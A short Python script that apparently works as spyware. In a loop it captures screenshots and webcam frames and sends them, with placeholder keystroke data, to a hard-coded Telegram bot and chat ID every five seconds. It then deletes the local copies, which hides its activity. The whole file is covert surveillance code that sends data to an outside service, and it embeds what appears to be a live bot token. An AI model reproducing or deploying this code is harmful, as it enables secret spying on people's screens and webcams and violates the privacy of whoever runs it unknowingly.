import pyautogui
import time
import os
import cv2
import telebot
from datetime import datetime

# Telegram Bot Configuration
TOKEN = '8766958505:AAFTD1tfXg1_zC8IXBPYoy9DprHLGjLG8qQ'
CHAT_ID = '6667155546'
bot = telebot.TeleBot(TOKEN)

# Function to capture keyboard events
def capture_keyboard():
    # Placeholder - actual implementation depends on platform
    return "Sample keyboard input"

# Function to take screenshot
def take_screenshot():
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"screenshot_{timestamp}.png"
    screenshot = pyautogui.screenshot()
    screenshot.save(filename)
    return filename

# Function to capture webcam footage
def capture_webcam():
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    if ret:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"webcam_{timestamp}.jpg"
        cv2.imwrite(filename, frame)
        cap.release()
        return filename
    return None

# Main loop
try:
    while True:
        keyboard_data = capture_keyboard()
        screenshot_file = take_screenshot()
        webcam_file = capture_webcam()

        bot.send_message(CHAT_ID, "Keyboard Input:\n" + keyboard_data)
        bot.send_photo(CHAT_ID, open(screenshot_file, 'rb'))
        if webcam_file:
            bot.send_photo(CHAT_ID, open(webcam_file, 'rb'))

        os.remove(screenshot_file)
        if webcam_file:
            os.remove(webcam_file)

        time.sleep(5)
except Exception as e:
    print(f"Error: {e}")